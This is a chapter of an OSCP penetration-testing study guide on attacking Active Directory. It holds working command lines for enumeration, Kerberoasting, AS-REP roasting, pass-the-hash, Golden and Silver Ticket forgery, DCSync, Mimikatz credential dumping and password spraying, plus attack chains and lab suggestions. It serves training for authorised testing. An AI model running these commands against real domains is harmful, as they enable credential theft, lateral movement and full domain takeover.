# 17. Active Directory Attacks

> Active Directory (AD) is deployed in ~95 % of Fortune 1000 enterprises.
> OSCP dedicates an entire exam chain to AD — mastering these techniques is
> non‑negotiable.

---

## 17.1 Active Directory Fundamentals

### Key Components

| Component | Description |
|-----------|-------------|
| **Domain** | Logical grouping of objects (users, computers, groups) sharing a common namespace |
| **Domain Controller (DC)** | Server running AD DS; holds NTDS.dit, authenticates users |
| **Forest / Tree** | Hierarchy of domains; forest is the security boundary |
| **Organisational Unit (OU)** | Container for applying Group Policy |
| **Group Policy Object (GPO)** | Policy linked to OUs/domains that configures computers & users |
| **NTDS.dit** | AD database file storing all password hashes |
| **Kerberos** | Default authentication protocol (port 88) |
| **LDAP** | Directory query protocol (port 389/636) |

### Authentication Protocols

```
Kerberos Flow (simplified)
──────────────────────────
1. AS-REQ  → Client sends username + encrypted timestamp to KDC
2. AS-REP  ← KDC returns TGT (Ticket Granting Ticket)
3. TGS-REQ → Client presents TGT, requests Service Ticket
4. TGS-REP ← KDC returns Service Ticket (TGS)
5. AP-REQ  → Client authenticates to service with TGS
6. AP-REP  ← Service confirms authentication

NTLM Flow (simplified)
───────────────────────
1. NEGOTIATE → Client requests NTLM auth
2. CHALLENGE ← Server sends challenge nonce
3. RESPONSE  → Client sends NTHash-encrypted challenge response
```

---

## 17.2 AD Enumeration

### Manual Enumeration (CMD / PowerShell)

```cmd
:: Domain information
net user /domain
net group /domain
net group "Domain Admins" /domain
net group "Domain Controllers" /domain
net accounts /domain

:: User details
net user <username> /domain

:: Trust relationships
nltest /trusted_domains

:: Computer enumeration
net group "Domain Computers" /domain
```

```powershell
# PowerShell AD Module (if available)
Import-Module ActiveDirectory
Get-ADUser -Filter * -Properties *
Get-ADGroup -Filter * | Select Name
Get-ADComputer -Filter * -Properties OperatingSystem
Get-ADDomain
Get-ADForest
Get-ADTrust -Filter *
```

### PowerView (PowerSploit)

PowerView is the go‑to offensive AD enumeration tool.

```powershell
# Load PowerView
Import-Module .\PowerView.ps1

# ---- Domain Info ----
Get-Domain
Get-DomainController
Get-DomainPolicy
(Get-DomainPolicy).SystemAccess          # password policy

# ---- Users ----
Get-DomainUser | Select cn, samaccountname, memberof
Get-DomainUser -SPN                       # Kerberoastable users
Get-DomainUser -PreAuthNotRequired        # AS-REP Roastable
Get-DomainUser -AdminCount 1              # privileged users

# ---- Groups ----
Get-DomainGroup | Select cn
Get-DomainGroupMember -Identity "Domain Admins" -Recurse
Get-DomainGroup -AdminCount 1

# ---- Computers ----
Get-DomainComputer | Select cn, operatingsystem
Get-DomainComputer -Unconstrained         # unconstrained delegation

# ---- Shares ----
Find-DomainShare -CheckShareAccess

# ---- GPOs ----
Get-DomainGPO | Select displayname, gpcfilesyspath
Get-DomainGPOLocalGroup                   # GPO-based local admin

# ---- ACLs ----
Find-InterestingDomainAcl -ResolveGUIDs
Get-DomainObjectAcl -Identity "<user>" -ResolveGUIDs

# ---- Sessions & Logged-on Users ----
Get-NetSession -ComputerName <dc>
Get-NetLoggedon -ComputerName <target>
Find-LocalAdminAccess                     # where current user is local admin
```

### BloodHound / SharpHound

BloodHound maps AD attack paths visually.

```powershell
# Collect data with SharpHound
.\SharpHound.exe -c All -d <domain> --zipfilename bloodhound.zip

# Alternative: PowerShell collector
Import-Module .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Temp

# Alternative: Python collector (from Linux)
bloodhound-python -d <domain> -u <user> -p <pass> -ns <dc-ip> -c all
```

**Key BloodHound Queries (Custom Cypher)**

| Query Purpose | Pre-built Query |
|---------------|----------------|
| Shortest path to Domain Admin | "Shortest Paths to Domain Admins from Owned Principals" |
| Kerberoastable users with path to DA | "Shortest Paths to Domain Admins from Kerberoastable Users" |
| Computers where Domain Users are local admin | "Find Computers where Domain Users are Local Admin" |
| Unconstrained delegation | "Find Computers with Unsupported Operating Systems" |
| All GPO controllers | "Find all GPO Controllers" |

```cypher
# Custom: Find all AS-REP roastable users
MATCH (u:User {dontreqpreauth: true}) RETURN u.name

# Custom: Find users with DCSync rights
MATCH (u)-[:MemberOf*1..]->(:Group)-[:DCSync|GetChanges|GetChangesAll]->(d:Domain) RETURN u.name, d.name

# Custom: Find local admins on a specific computer
MATCH (c:Computer {name: 'TARGET.DOMAIN.LOCAL'})<-[:AdminTo]-(u) RETURN u.name
```

### ldapsearch (From Linux)

```bash
# Anonymous bind (if allowed)
ldapsearch -x -H ldap://<dc-ip> -b "DC=domain,DC=local"

# Authenticated
ldapsearch -x -H ldap://<dc-ip> -D "CN=user,DC=domain,DC=local" -w 'password' -b "DC=domain,DC=local"

# Find users
ldapsearch -x -H ldap://<dc-ip> -D "user@domain.local" -w 'password' -b "DC=domain,DC=local" "(objectClass=user)" cn sAMAccountName memberOf

# Find SPNs (Kerberoastable accounts)
ldapsearch -x -H ldap://<dc-ip> -D "user@domain.local" -w 'password' -b "DC=domain,DC=local" "(&(objectClass=user)(servicePrincipalName=*))" sAMAccountName servicePrincipalName
```

---

## 17.3 Kerberos Attacks

### Kerberoasting

> Request TGS tickets for service accounts → crack offline → get plaintext password.

**Why it works:** Any domain user can request a TGS for any SPN. The TGS is
encrypted with the service account's NTLM hash.

```bash
# From Linux — Impacket
impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <dc-ip> -request -outputfile kerberoast.txt

# Crack with Hashcat (mode 13100 for TGS-REP etype 23)
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

```powershell
# From Windows — Rubeus
.\Rubeus.exe kerberoast /outfile:kerberoast.txt

# From Windows — PowerView
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty Hash | Out-File kerberoast.txt
```

### AS-REP Roasting

> Target accounts with "Do not require Kerberos preauthentication" enabled.

```bash
# From Linux — Impacket
impacket-GetNPUsers <domain>/ -dc-ip <dc-ip> -usersfile users.txt -format hashcat -outputfile asrep.txt

# If you have valid creds, auto-enumerate
impacket-GetNPUsers <domain>/<user>:<pass> -dc-ip <dc-ip> -request -format hashcat -outputfile asrep.txt

# Crack with Hashcat (mode 18200 for AS-REP etype 23)
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

```powershell
# From Windows — Rubeus
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
```

### Targeted Kerberoasting / AS-REP Roasting

If you have **GenericAll** / **GenericWrite** on a user:

```powershell
# Set an SPN on a target user → then Kerberoast them
Set-DomainObject -Identity <target> -Set @{serviceprincipalname='fake/YOURFAKE'}
Invoke-Kerberoast -Identity <target>

# Enable "don't require preauth" → then AS-REP Roast
Set-DomainObject -Identity <target> -XOR @{useraccountcontrol=4194304}
```

---

## 17.4 Lateral Movement

### Pass-the-Hash (PtH)

> Use NTLM hash directly — no plaintext password needed.

```bash
# Impacket — psexec
impacket-psexec <domain>/<user>@<target> -hashes :<ntlm-hash>

# Impacket — wmiexec (no service creation, stealthier)
impacket-wmiexec <domain>/<user>@<target> -hashes :<ntlm-hash>

# Impacket — smbexec
impacket-smbexec <domain>/<user>@<target> -hashes :<ntlm-hash>

# CrackMapExec / NetExec
crackmapexec smb <target> -u <user> -H <ntlm-hash> -d <domain>
crackmapexec smb <target> -u <user> -H <ntlm-hash> -d <domain> -x "whoami"

# Evil-WinRM
evil-winrm -i <target> -u <user> -H <ntlm-hash>
```

### Pass-the-Ticket (PtT)

> Inject a Kerberos ticket (.kirbi / .ccache) into memory.

```powershell
# Windows — Rubeus
.\Rubeus.exe ptt /ticket:<base64-ticket>

# Windows — Mimikatz
kerberos::ptt <ticket.kirbi>
```

```bash
# Linux — export ticket
export KRB5CCNAME=/path/to/ticket.ccache
impacket-psexec <domain>/<user>@<target> -k -no-pass
impacket-wmiexec <domain>/<user>@<target> -k -no-pass
```

### Overpass-the-Hash (OPTH)

> Convert NTLM hash into a Kerberos TGT, then use Kerberos auth.

```powershell
# Mimikatz — creates process with new ticket
sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash> /run:powershell.exe

# Rubeus — request TGT using hash
.\Rubeus.exe asktgt /user:<user> /domain:<domain> /rc4:<ntlm-hash> /ptt
```

```bash
# Linux — Impacket
impacket-getTGT <domain>/<user> -hashes :<ntlm-hash>
export KRB5CCNAME=<user>.ccache
impacket-psexec <domain>/<user>@<target> -k -no-pass
```

### Lateral Movement Tools Comparison

| Tool | Protocol | Requirements | Detection Level |
|------|----------|-------------|----------------|
| `impacket-psexec` | SMB (445) | Admin + SMB access | High (service creation) |
| `impacket-wmiexec` | WMI (135) | Admin + DCOM access | Medium |
| `impacket-smbexec` | SMB (445) | Admin + SMB access | Medium |
| `impacket-atexec` | Task Scheduler | Admin access | Low |
| `evil-winrm` | WinRM (5985/5986) | WinRM enabled + admin | Low |
| `crackmapexec` | Multiple | Varies | Varies |
| PsExec (Sysinternals) | SMB (445) | Admin access | High |
| `Enter-PSSession` | WinRM (5985) | WinRM enabled | Low |

### WinRM Lateral Movement

```powershell
# PowerShell remoting (requires WinRM enabled)
$cred = Get-Credential
Enter-PSSession -ComputerName <target> -Credential $cred
Invoke-Command -ComputerName <target> -Credential $cred -ScriptBlock { whoami }

# If you have a session (e.g., after OPTH)
Enter-PSSession -ComputerName <target>
```

---

## 17.5 Domain Persistence

### Silver Ticket

> Forge a TGS for a specific service using the service account's NTLM hash.

```powershell
# Mimikatz
kerberos::golden /sid:<domain-SID> /domain:<domain> /target:<target-fqdn> /service:<service> /rc4:<service-account-ntlm> /user:<fake-user> /ptt

# Common services: cifs, http, mssql, host, ldap, wsman
```

```bash
# Impacket
impacket-ticketer -nthash <service-ntlm> -domain-sid <domain-SID> -domain <domain> -spn <service>/<target-fqdn> <fake-user>
export KRB5CCNAME=<fake-user>.ccache
impacket-psexec <domain>/<fake-user>@<target> -k -no-pass
```

### Golden Ticket

> Forge a TGT using the **krbtgt** account hash — impersonate anyone, access anything.

```powershell
# Mimikatz (requires krbtgt hash + domain SID)
kerberos::golden /user:<any-user> /domain:<domain> /sid:<domain-SID> /krbtgt:<krbtgt-ntlm> /ptt

# Get domain SID
whoami /user
# Or via PowerView
Get-DomainSID
```

```bash
# Impacket
impacket-ticketer -nthash <krbtgt-ntlm> -domain-sid <domain-SID> -domain <domain> <any-user>
export KRB5CCNAME=<any-user>.ccache
impacket-psexec <domain>/<any-user>@<dc> -k -no-pass
```

### DCSync Attack

> Replicate AD data as if you were a Domain Controller — extract all hashes.

**Prerequisite:** Replicating Directory Changes + Replicating Directory Changes All
rights (Domain Admins, Enterprise Admins, DC machine accounts by default).

```bash
# Impacket — dump all hashes
impacket-secretsdump <domain>/<user>:<pass>@<dc-ip>

# Dump specific user
impacket-secretsdump <domain>/<user>:<pass>@<dc-ip> -just-dc-user <target-user>

# Using hash instead of password
impacket-secretsdump <domain>/<user>@<dc-ip> -hashes :<ntlm-hash>
```

```powershell
# Mimikatz
lsadump::dcsync /domain:<domain> /user:Administrator
lsadump::dcsync /domain:<domain> /user:krbtgt
lsadump::dcsync /domain:<domain> /all /csv
```

---

## 17.6 Credential Extraction (Mimikatz)

```powershell
# Run as Administrator
.\mimikatz.exe

# Elevate privileges
privilege::debug

# ---- Dump logon passwords (plaintext, NTLM, Kerberos tickets) ----
sekurlsa::logonpasswords

# ---- Dump specific credential stores ----
sekurlsa::wdigest              # WDigest plaintext (if enabled)
sekurlsa::kerberos             # Kerberos tickets
sekurlsa::msv                  # NTLM hashes
sekurlsa::credman              # Credential Manager

# ---- SAM database ----
lsadump::sam                   # local SAM hashes
lsadump::secrets               # LSA secrets (service account passwords)
lsadump::cache                 # cached domain credentials (DCC2)

# ---- Ticket extraction ----
sekurlsa::tickets /export      # export all Kerberos tickets
kerberos::list /export

# ---- Token manipulation ----
token::elevate                 # impersonate SYSTEM
token::elevate /domainadmin    # impersonate domain admin (if token available)
```

---

## 17.7 AD Attack Methodology — Decision Tree

```mermaid
flowchart TD
    A[Initial Domain Access] --> B{Can you enumerate?}
    B -->|Yes| C[Run BloodHound/SharpHound]
    B -->|No creds| D[LLMNR/NBT-NS Poisoning<br>Responder]
    D --> E[Captured NTLMv2 Hash]
    E --> F{Crackable?}
    F -->|Yes| G[Domain Credentials!]
    F -->|No| H[NTLM Relay to<br>SMB/LDAP/HTTP]
    
    G --> C
    C --> I{Attack Path Found?}
    I -->|Kerberoastable SPN| J[Kerberoast → Crack TGS]
    I -->|AS-REP Roastable| K[AS-REP Roast → Crack]
    I -->|Local Admin somewhere| L[Lateral Movement<br>PtH / WinRM / PsExec]
    I -->|ACL abuse path| M[Targeted Kerberoast<br>/ Force Change Pass<br>/ Add to Group]
    I -->|Unconstrained Delegation| N[Coerce Auth + Capture TGT]
    
    J --> O[Service Account Password]
    K --> O
    O --> P{Is Account Privileged?}
    P -->|Yes| Q[Domain Admin Access!]
    P -->|No| L
    
    L --> R[Dump Creds on New Host]
    R --> S{DA creds found?}
    S -->|Yes| Q
    S -->|No| L
    
    Q --> T[DCSync — Dump All Hashes]
    T --> U[Golden Ticket / Persistence]
    
    M --> P
    N --> Q
```

---

## 17.8 Common OSCP AD Scenarios

### Scenario 1: Kerberoasting Chain

```
1. Get initial foothold (e.g., web shell)
2. Enumerate SPNs: impacket-GetUserSPNs
3. Crack TGS → service account password
4. Service account is local admin on server
5. PtH / evil-winrm → server
6. Dump creds → find DA hash
7. PtH → Domain Controller
```

### Scenario 2: Password Spray + Lateral Movement

```
1. Enumerate users via LDAP / Kerbrute
2. Password spray: crackmapexec smb <subnet> -u users.txt -p 'Autumn2024!'
3. Valid cred found → enumerate shares, sessions
4. Find local admin access: crackmapexec smb <subnet> -u user -p pass --local-auth
5. Dump SAM: crackmapexec smb <target> -u user -p pass --sam
6. PtH across network
7. Land on host with DA session → dump with Mimikatz
8. DCSync
```

### Scenario 3: ACL Abuse

```
1. Run BloodHound
2. Find: Owned User → GenericAll → Target User (Kerberoastable)
3. Set SPN on target: Set-DomainObject -Identity target -Set @{serviceprincipalname='x/y'}
4. Kerberoast target → crack
5. Target is admin on DC → PsExec → Domain Admin
```

---

## 17.9 Useful AD One-Liners

```bash
# User enumeration with Kerbrute
kerbrute userenum -d <domain> --dc <dc-ip> users.txt

# Password spraying with Kerbrute
kerbrute passwordspray -d <domain> --dc <dc-ip> users.txt 'Password123!'

# Enumerate shares
crackmapexec smb <target> -u <user> -p <pass> --shares

# Check for local admin access across subnet
crackmapexec smb <subnet>/24 -u <user> -p <pass> --local-auth

# Dump SAM remotely
crackmapexec smb <target> -u <user> -p <pass> --sam

# Dump LSA secrets remotely
crackmapexec smb <target> -u <user> -p <pass> --lsa

# Check for password policy
crackmapexec smb <dc-ip> -u <user> -p <pass> --pass-pol

# RID brute force (enumerate users without creds)
crackmapexec smb <dc-ip> -u '' -p '' --rid-brute

# Enumerate logged-on users
crackmapexec smb <target> -u <user> -p <pass> --loggedon-users
```

---

## 17.10 Lab Setup — Practice AD Attacks

| Platform | Cost | Notes |
|----------|------|-------|
| **Hack The Box — Active Directory track** | VIP ($14/mo) | Machines: Forest, Sauna, Cascade, Resolute |
| **TryHackMe — AD rooms** | Premium ($10/mo) | Rooms: Attacktive Directory, Post-Exploitation, Wreath |
| **Proving Grounds Practice** | $19/mo | OffSec official practice — closest to OSCP |
| **GOAD (Game of Active Directory)** | Free | Self-hosted AD lab with Vagrant |
| **Build your own** | Free (licenses) | 1 DC + 2 workstations in VirtualBox |

---

## Examples

| File | Description |
|------|-------------|
| [examples/ad-attack-cheatsheet.md](examples/ad-attack-cheatsheet.md) | AD attack command quick reference |
| [examples/bloodhound-guide.md](examples/bloodhound-guide.md) | BloodHound setup and query guide |

---

**← Previous: [16-windows-privilege-escalation](../16-windows-privilege-escalation/README.md)**
**→ Next: [18-pivoting-and-tunneling](../18-pivoting-and-tunneling/README.md)**
